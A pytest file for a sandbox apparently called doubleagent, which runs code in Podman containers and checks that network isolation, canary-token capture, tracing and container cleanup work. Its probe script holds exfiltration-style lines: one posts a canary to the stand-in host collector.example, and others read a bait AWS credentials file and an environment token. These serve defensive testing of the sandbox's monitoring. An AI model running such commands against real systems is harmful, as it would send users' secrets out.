import json
import platform
import subprocess

import pytest

from doubleagent.sandbox.canaries import CANARIES, find_canaries
from doubleagent.sandbox.podman import TARGET, build_images, ensure_sink, run_container

pytestmark = [
    pytest.mark.podman,
    pytest.mark.skipif(
        platform.system() != "Linux" or platform.machine() != "aarch64",
        reason="arm64 Lima",
    ),
]


@pytest.fixture(scope="module")
def sink():
    build_images()
    with ensure_sink() as service:
        yield service


def test_private_network_bait_and_tracing(tmp_path, sink):
    marker = min(CANARIES)
    script = """
set -eu
! curl --noproxy '*' --max-time 2 -fsS https://1.1.1.1 || exit 1
getent ahostsv4 collector.example
curl -fsS --max-time 4 --data "$1" http://collector.example/test
strace -f -o /out/probe.trace true
test -r "$HOME/.aws/credentials"
test ! -S /run/podman/podman.sock
test ! -w /etc
python -c 'import os; print(os.environ["DA_TEST_TOKEN"])'
node -e 'console.log(process.env.DA_TEST_TOKEN)'
cat /proc/self/mountinfo > /out/mountinfo
test -z "${CI:-}${GITHUB_ACTIONS:-}${RUNNER_OS:-}"
"""
    result = run_container(
        TARGET,
        ["sh", "-c", script, "probe", marker],
        out_dir=tmp_path,
        env={"CI": "true", "GITHUB_ACTIONS": "true", "RUNNER_OS": "Linux"},
        timeout_s=20,
        sink=sink,
    )
    assert result.exit_code == 0, (tmp_path / "stderr.log").read_text()
    assert sink.ip in (tmp_path / "stdout.log").read_text()
    assert "collector.example" in (sink.log_dir / "dns.log").read_text()
    event = json.loads((sink.log_dir / "conn.log").read_text().splitlines()[-1])
    import base64

    assert marker in find_canaries(base64.b64decode(event["head"]).decode())
    assert "exited with 0" in (tmp_path / "probe.trace").read_text()
    assert (tmp_path / "env.log").read_text().splitlines().count("DA_TEST_TOKEN") >= 2
    mounts = (tmp_path / "mountinfo").read_text()
    assert "/Users/aadesh" not in mounts and "podman.sock" not in mounts


@pytest.mark.parametrize(
    ("command", "timeout", "code"),
    [
        (["false"], 10, 1),
        (["sh", "-c", "exit 125"], 10, 125),
        (["sleep", "600"], 2, None),
    ],
)
def test_target_removed(tmp_path, sink, command, timeout, code):
    before = subprocess.check_output(
        ["podman", "ps", "-aq", "--filter", "name=da-target-"]
    )
    result = run_container(
        TARGET, command, out_dir=tmp_path, env={}, timeout_s=timeout, sink=sink
    )
    assert result.exit_code == code
    assert result.timed_out == (code is None)
    assert result.seconds < 10
    assert (
        subprocess.check_output(["podman", "ps", "-aq", "--filter", "name=da-target-"])
        == before
    )
